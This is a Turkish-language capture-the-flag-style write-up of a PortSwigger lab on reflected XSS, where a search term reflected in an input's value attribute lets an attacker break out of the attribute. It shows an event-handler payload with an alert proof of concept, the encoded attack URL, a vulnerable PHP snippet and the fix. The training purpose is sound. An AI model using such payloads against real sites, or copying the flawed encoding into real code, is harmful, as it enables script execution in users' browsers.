---
title: "Reflected XSS into attribute with angle brackets HTML-encoded"
short_title: "Reflected XSS · attribute context"
slug: reflected-xss-attribute-angle-brackets-encoded
order: 10
date: 2026-12-06
platform: "PortSwigger Academy"
lab_url: "https://portswigger.net/web-security/cross-site-scripting/contexts/lab-attribute-angle-brackets-html-encoded"
category: "Cross-Site Scripting"
difficulty: "Apprentice"
tags: [xss, reflected-xss, attribute-context, event-handler, owasp-a03]
description: "Arama terimi bir input etiketinin value özniteliğine yansıtılıyor; açılı parantezler kodlanıyor ancak çift tırnak kodlanmadığından öznitelik bağlamından çıkılıp olay yöneticisi enjekte edilebiliyor."
tldr:
  vuln: "`search` parametresinde reflected XSS (HTML öznitelik bağlamı)"
  impact: "Kurbanın tarayıcısında keyfi JavaScript çalıştırma"
  root_cause: "Açılı parantezler (`<`, `>`) kodlanıyor ancak çift tırnak (`\"`) kodlanmadığından öznitelik bağlamından çıkılabiliyor"
  fix: "Bağlam duyarlı çıktı kodlama: öznitelik bağlamında `\"` dahil tüm HTML meta karakterlerini kodlamak"
---

## Senaryo

Blog uygulamasının arama işlevi, aranan terimi sonuç sayfasında geri yansıtıyor. Açılı parantezler HTML kodlanıyor ancak arama terimi aynı zamanda bir `<input>` etiketinin `value` özniteliğinde de yansıtılıyor. Hedef, `alert` fonksiyonunu çağıran bir reflected XSS saldırısı gerçekleştirmek.

## Keşif

Arama kutusuna `test` yazıldığında yanıtta iki yansıma noktası bulunuyor:

```http
GET /?search=test HTTP/2
Host: <lab-id>.web-security-academy.net
```

**Yansıma 1** — sonuç başlığı (element içeriği bağlamı):

```html
<h1>0 search results for 'test'</h1>
```

**Yansıma 2** — arama kutusu (öznitelik bağlamı):

```html
<input type="text" name="search" value="test">
```

## Analiz

Hangi karakterlerin kodlandığını test etmek için özel karakterler içeren bir probe gönderilir:

```http
GET /?search=xss1a2b<>"'/ HTTP/2
```

**Yansıma 1** (element içeriği):

```html
<h1>0 search results for 'xss1a2b&lt;&gt;"'/'</h1>
```

`<` ve `>` kodlanmış (`&lt;`, `&gt;`). Yeni etiket enjekte edilemez.

**Yansıma 2** (öznitelik):

```html
<input type="text" name="search" value="xss1a2b&lt;&gt;"'/"> 
```

`<` ve `>` yine kodlanmış, ancak **çift tırnak (`"`) kodlanmamış**. Bu, `value` özniteliğini kapatıp yeni öznitelikler eklemeye olanak tanıyor.

Açılı parantezler kodlandığı için yeni bir HTML etiketi oluşturulamaz. Ancak öznitelik bağlamından çıkıldığında **aynı etiketin** içine olay yöneticisi (event handler) eklenebilir.

## İstismar

Özniteliği kapatıp bir olay yöneticisi ekleyen payload:

```text
" onfocus=alert(1) autofocus x="
```

Parça parça:

| Parça | İşlev |
|---|---|
| `"` | `value` özniteliğini kapatır |
| `onfocus=alert(1)` | Element odak aldığında `alert(1)` çalıştırır |
| `autofocus` | Sayfa yüklendiğinde elementin otomatik odak almasını sağlar |
| `x="` | Kalan tırnağı temiz kapatır, HTML bozulmasını önler |

Sonuçta oluşan HTML:

```html
<input type="text" name="search" value="" onfocus=alert(1) autofocus x="">
```

Tarayıcı sayfayı yüklediğinde `autofocus` input'a odak verir, `onfocus` tetiklenir ve `alert(1)` çalışır. Kullanıcı etkileşimi gerekmez.

Saldırı URL'i:

```text
https://<lab-id>.web-security-academy.net/?search=%22+onfocus%3Dalert(1)+autofocus+x%3D%22
```

> **İPUCU** `autofocus` olmadan saldırı yalnızca kullanıcı arama kutusuna tıkladığında tetiklenir. `autofocus` eklemek saldırıyı otomatik hale getirir. Alternatif olarak `onmouseover` gibi kullanıcı etkileşimine bağlı yöneticiler de kullanılabilir.
{: .tip }

## Kök neden

Sunucu, açılı parantezleri kodlayarak element içeriği bağlamında XSS'i engelliyor ancak çift tırnağı kodlamıyor. Öznitelik bağlamında çift tırnak yapısal bir karakter olduğundan bu eksik kodlama yeni bir saldırı yolu açıyor.

```php
// Eksik: yalnızca < ve > kodlanıyor
$search = str_replace(['<', '>'], ['&lt;', '&gt;'], $_GET['search']);
echo '<input type="text" name="search" value="' . $search . '">';
```

## Düzeltme

Öznitelik bağlamında `<`, `>`, `"`, `'` ve `&` karakterlerinin tamamı kodlanmalı:

```php
echo '<input type="text" name="search" value="' . htmlspecialchars($_GET['search'], ENT_QUOTES | ENT_HTML5, 'UTF-8') . '">';
```

`htmlspecialchars` ile `ENT_QUOTES` bayrağı kullanıldığında çift ve tek tırnak dahil tüm HTML meta karakterleri kodlanır.

Ek savunma:

- Otomatik kaçışlayan şablon motorları (Jinja2, Twig, Blade, JSX) bağlam duyarlı kodlamayı varsayılan olarak uygular.
- **CSP** satır içi olay yöneticilerini engelleyerek bu payload'ı etkisiz kılar: `script-src 'self'` politikası `onfocus=alert(1)` gibi inline handler'ları çalıştırmaz.

## Çıkarımlar

- XSS korumasında **bağlam** her şeydir. Aynı karakter bir bağlamda zararsız, diğerinde tehlikeli olabilir. `<` kodlamak element içeriğinde yeterli olsa da öznitelik bağlamında `"` kodlanmazsa savunma eksik kalır.
- Açılı parantezler kodlandığında yeni etiket oluşturulamaz, ancak mevcut etiketin öznitelikleri manipüle edilebilir. Bu, bağlam farkındalığının neden kritik olduğunu gösterir.
- Reflected XSS testinde her yansıma noktası ayrı ayrı ve kendi bağlamında değerlendirilmeli; bir noktada güvenli olan kodlama başka bir noktada yetersiz olabilir.
